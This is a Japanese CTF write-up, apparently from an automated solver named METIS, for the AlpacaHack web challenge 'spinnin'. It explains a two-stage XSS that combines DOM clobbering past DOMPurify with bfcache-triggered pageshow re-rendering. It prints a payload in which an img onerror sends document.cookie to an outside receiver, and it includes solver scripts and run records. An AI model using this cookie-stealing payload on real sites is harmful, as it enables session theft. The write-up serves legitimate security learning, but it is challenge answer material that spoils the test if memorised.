# Spinnin'

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily B-SIDE 2026-11 |
| 問題番号 | spinnin |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-29 01:06 JST） |
| Flag | `⟦answer:alpacahack-daily-b-side-2026-11/spinnin.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web, xss, dompurify, dom-clobbering, bfcache |
| 問題URL | https://alpacahack.com/daily-bside/challenges/spinnin |
| METIS run | `c9af316b1558469dafdd01c8e641b96f` |

## 概要

DOMPurify を通した入力を textarea に入れ、pageshow のたびに getElementById('input').value を innerHTML に入れるページ。サニタイザが残す <textarea id="input"> で入力欄を DOM clobbering し、bfcache からの復元で pageshow を再発火させて、エスケープの解けた <img onerror> を実行させた。フラグはボットの外向き通信が無いため、問題付属の RequestBin に送らせた。

## 解析

サーバは isomorphic-dompurify 3.14.0 で content を消毒し、EJS の <%= %> で textarea の中に出力する。textarea は RCDATA なので value は消毒結果そのものになる。render() は pageshow とボタンで document.getElementById('input').value を #content.innerHTML に代入する。#content は本物の #input より前にあるため、一度目の render() で #content に入った <textarea id="input"> が getElementById で優先され、その value（&lt; が < に戻った文字列）が二度目の render() で innerHTML に入る。DOMPurify の SANITIZE_DOM は document や form のプロパティと衝突する id しか止めず、input は通る。

## 解法

攻撃用ページを RequestBin のルートとして text/html で配信し、ボットに読ませる。ページは自分自身を名前 p のポップアップで開き、本体のタブを http://web:3001/?content=<textarea id="input">&lt;img src=x onerror="location='RECEIVER?c='+encodeURIComponent(document.cookie)"&gt;</textarea> に遷移させる。2 秒後にポップアップが opener.location をページの #back に変えて自分を閉じる（opener 関係が残ると bfcache に入らない）。#back のページは history.back() を呼び、アプリのページが bfcache から戻って pageshow が再発火し、onerror が cookie を RequestBin に送る。最初は受信先を webhook.site にしたが届かず、ボットから外部への通信は無いと判断して RequestBin に切り替えた。

## 使用したスクリプト

- [gen.py](files/spinnin/gen.py)
- [attacker2l.html](files/spinnin/attacker2l.html)
- [run2.sh](files/spinnin/run2.sh)

## 学び・再利用できる手法

- 消毒済みの HTML が textarea を経由して再び innerHTML に入る構成では、id の衝突（DOM clobbering）で読み出し元をすり替えられないか確かめる。
- pageshow は bfcache 復元でも発火する。opener 関係が残っていると bfcache に入らない。
- 問題環境に RequestBin が付いているときは、ボットが外へ出られない前提で受信先と配信先をそちらに置く。

- **DOM clobbering と bfcache 復元による二段階の XSS**（web）: 消毒済み HTML の中の textarea id がページ本来の入力欄より先に getElementById で見つかると、その value（実体参照が解けた文字列）が再度 innerHTML に入る。pageshow で描画するページなら、別ウィンドウで遷移させて history.back() で bfcache から戻し、二度目の描画を起こせる。
  - 適用条件: 消毒後の HTML を innerHTML に入れ、同じ id の要素を後で読み直す処理があること。読み直しが pageshow などで再発火できること。DOMPurify の SANITIZE_DOM が止めない id（input など）であること。

## METISの記録

- 期間: 2026-11-29 00:42 JST 〜 2026-11-29 01:06 JST
- 使用アクション数: 17（official_flag_submission_browser ×1, read_only_artifact_analysis ×2, sandboxed_dynamic_execution ×4, scoped_web_requests ×10）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-29 01:06 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 368,751 | `1ef661378f91eb1bb509bd79da22c4550cbc39963f0ae01569b1e532b8394066` |
| 01-00-spinnin.tar.gz | 35,846 | `18fba2ea3442fab5aab62181c5cf5c83a56d8fa2a507f4c4198f114e3368c939` |
| .metis-web/7866d945461c4d3bba6fe3f212ad53b6.bin | 1,755 | `e18d748043a44601e1023839b5d3797c901484aeb3c68434bca5c0f3433e62f7` |
| .metis-web/842093ea5e5e45219a94ec8aa8631cc7.bin | 4,815 | `fb997c98660d89756bf692f1758592b4353fb1cc758e9d1e2f9381a5a1be2408` |
| .metis-web/cb192fda63374801b850255166a2f16d.bin | 588 | `01948dea145962596970bbde7a1429bb453b0218abfcc5e38e79e65bcd8fed12` |
| .metis-web/e15ed566e55f4cefbe33447308056bd1.bin | 2 | `565339bc4d33d72817b583024112eb7f5cdf3e5eef0252d6ec1b9c9a94e12bb3` |
| .metis-web/cb8a47712a784dd69ba9626c9a3f0d8b.bin | 4,815 | `fb997c98660d89756bf692f1758592b4353fb1cc758e9d1e2f9381a5a1be2408` |
| .metis-web/7c98a2efc5bf4ac7901467cffb1b209a.bin | 4,815 | `fb997c98660d89756bf692f1758592b4353fb1cc758e9d1e2f9381a5a1be2408` |
| .metis-web/7d5290f2e9e84be9b574b9ce9725bf2b.bin | 4,815 | `fb997c98660d89756bf692f1758592b4353fb1cc758e9d1e2f9381a5a1be2408` |
| .metis-web/52892d8a135c4716a1fc088a14e8c069.bin | 4,815 | `fb997c98660d89756bf692f1758592b4353fb1cc758e9d1e2f9381a5a1be2408` |
| .metis-web/3117939c250d4270a2c39e1b732b7147.bin | 577 | `7a1a137e8457dbddaf21653a58eb2018c6841d7cbf4383fdbd6237c5965f17d2` |
| .metis-web/3f9f08c78d12451a985bfd5e9d548e8e.bin | 2 | `565339bc4d33d72817b583024112eb7f5cdf3e5eef0252d6ec1b9c9a94e12bb3` |

<sub>METIS writeup — 更新: 2026-11-29 01:06 JST</sub>
